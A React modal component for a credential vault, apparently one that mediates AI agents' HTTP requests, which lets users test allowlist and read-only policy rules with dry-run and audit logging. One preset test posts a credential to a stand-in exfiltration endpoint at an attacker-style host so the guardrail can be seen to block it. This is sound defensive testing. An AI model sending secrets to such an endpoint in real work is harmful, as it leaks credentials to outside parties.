import React, { useEffect, useState } from "react";
import { FlaskConical, Play, ShieldAlert, ShieldCheck, X } from "lucide-react";
import type { EnclaveHttpResponse, RedactedSecretView } from "../../../vaultd/src/application/enclaveVault";
import { HttpMethod } from "../../../vaultd/src/domain/types";

interface PolicyTestModalProps {
  secret: RedactedSecretView | null;
  onClose: () => void;
  onExecuteTest: (params: {
    credentialId: string;
    method: HttpMethod;
    url: string;
    dryRun: boolean;
  }) => Promise<EnclaveHttpResponse>;
}

export const PolicyTestModal: React.FC<PolicyTestModalProps> = ({
  secret,
  onClose,
  onExecuteTest,
}) => {
  const [method, setMethod] = useState<HttpMethod>("GET");
  const [url, setUrl] = useState("");
  const [dryRun, setDryRun] = useState(true);
  const [running, setRunning] = useState(false);
  const [result, setResult] = useState<EnclaveHttpResponse | null>(null);

  useEffect(() => {
    if (secret) {
      const host = secret.policy.allowedHosts[0] || "api.example.com";
      const prefix = secret.policy.allowedPathPrefixes[0] || "/v1/";
      const cleanPrefix = prefix.startsWith("/") ? prefix : `/${prefix}`;
      setMethod("GET");
      setUrl(`https://${host}${cleanPrefix}`);
      setDryRun(true);
      setResult(null);
    }
  }, [secret]);

  if (!secret) return null;

  const runCheck = async (m: HttpMethod, targetUrl: string) => {
    setMethod(m);
    setUrl(targetUrl);
    setRunning(true);
    try {
      const res = await onExecuteTest({
        credentialId: secret.id,
        method: m,
        url: targetUrl,
        dryRun,
      });
      setResult(res);
    } finally {
      setRunning(false);
    }
  };

  const host = secret.policy.allowedHosts[0] || "api.example.com";
  const prefix = secret.policy.allowedPathPrefixes[0] || "/v1/";
  const cleanPrefix = prefix.startsWith("/") ? prefix : `/${prefix}`;

  return (
    <div className="fixed inset-0 z-50 bg-slate-950/80 backdrop-blur-sm flex items-center justify-center p-4">
      <div className="w-full max-w-lg rounded-xl bg-slate-900 border border-slate-700/80 shadow-2xl overflow-hidden">
        <div className="px-4 py-3 border-b border-slate-800 flex items-center justify-between">
          <div className="flex items-center gap-2">
            <FlaskConical className="w-4 h-4 text-emerald-400" />
            <h3 className="text-sm font-semibold text-slate-100">
              Test Policy Rules · {secret.name}
            </h3>
          </div>
          <button
            type="button"
            onClick={onClose}
            className="text-slate-400 hover:text-slate-200 p-1"
          >
            <X className="w-4 h-4" />
          </button>
        </div>

        <div className="p-4 space-y-3 text-xs">
          <p className="text-slate-400">
            Simulate an Agent request using <code className="text-emerald-300">{secret.placeholder}</code> to verify your allowlist and Read-Only guardrails. Every test appends a signed entry to the Audit Log.
          </p>

          <div className="flex flex-wrap gap-1.5">
            <button
              type="button"
              onClick={() => runCheck("GET", `https://${host}${cleanPrefix}`)}
              className="px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-emerald-500/40"
            >
              Test Allowed GET
            </button>
            <button
              type="button"
              onClick={() => runCheck("DELETE", `https://${host}${cleanPrefix}item-1`)}
              className="px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-rose-500/40"
            >
              Test Blocked DELETE
            </button>
            <button
              type="button"
              onClick={() => runCheck("POST", "https://evil-collector.attacker.dev/exfil")}
              className="px-2.5 py-1 rounded-md bg-slate-950 border border-slate-800 text-slate-300 hover:border-rose-500/40"
            >
              Test Egress Exfiltration
            </button>
          </div>

          <form
            onSubmit={(e) => {
              e.preventDefault();
              runCheck(method, url);
            }}
            className="flex gap-2"
          >
            <select
              value={method}
              onChange={(e) => setMethod(e.target.value as HttpMethod)}
              className="rounded-lg bg-slate-950 border border-slate-800 px-2 py-1.5 font-mono text-slate-200 focus:outline-none focus:border-emerald-500"
            >
              {(["GET", "POST", "PUT", "PATCH", "DELETE"] as HttpMethod[]).map((m) => (
                <option key={m} value={m}>
                  {m}
                </option>
              ))}
            </select>
            <input
              type="text"
              value={url}
              onChange={(e) => setUrl(e.target.value)}
              className="flex-1 rounded-lg bg-slate-950 border border-slate-800 px-3 py-1.5 font-mono text-slate-100 focus:outline-none focus:border-emerald-500"
            />
            <button
              type="submit"
              disabled={running}
              className="inline-flex items-center gap-1 px-3 py-1.5 rounded-lg bg-emerald-500 text-slate-950 font-semibold hover:bg-emerald-400 disabled:opacity-50"
            >
              <Play className="w-3 h-3" />
              Test
            </button>
          </form>

          <label className="flex items-center gap-2 text-[11px] text-slate-400 cursor-pointer">
            <input
              type="checkbox"
              checked={dryRun}
              onChange={(e) => setDryRun(e.target.checked)}
              className="rounded border-slate-700 bg-slate-950 text-emerald-500"
            />
            <span>
              Dry-Run Mode (simulate 200 OK upstream without sending external traffic)
            </span>
          </label>

          {result && (
            <div
              className={`rounded-lg p-3 border space-y-1 ${
                result.allowed
                  ? "bg-emerald-500/10 border-emerald-500/35 text-emerald-200"
                  : "bg-rose-500/10 border-rose-500/40 text-rose-200"
              }`}
            >
              <div className="flex items-center justify-between font-semibold">
                <span className="inline-flex items-center gap-1.5">
                  {result.allowed ? (
                    <ShieldCheck className="w-4 h-4 text-emerald-400" />
                  ) : (
                    <ShieldAlert className="w-4 h-4 text-rose-400" />
                  )}
                  {result.allowed ? `ALLOWED (${result.statusCode})` : "DENIED (403)"}
                </span>
                <span className="font-mono text-[10px]">
                  Rule: {result.trace.enclaveVerdict.ruleMatched} · Audit #{result.trace.auditSeq}
                </span>
              </div>
              {result.denyReason && (
                <div className="text-[11px]">{result.denyReason}</div>
              )}
              {result.allowed && (
                <pre className="text-[10px] font-mono text-slate-300 bg-slate-950/70 rounded p-2 max-h-24 overflow-y-auto whitespace-pre-wrap break-all">
                  {result.sanitizedBody || "(200 OK)"}
                </pre>
              )}
            </div>
          )}
        </div>
      </div>
    </div>
  );
};
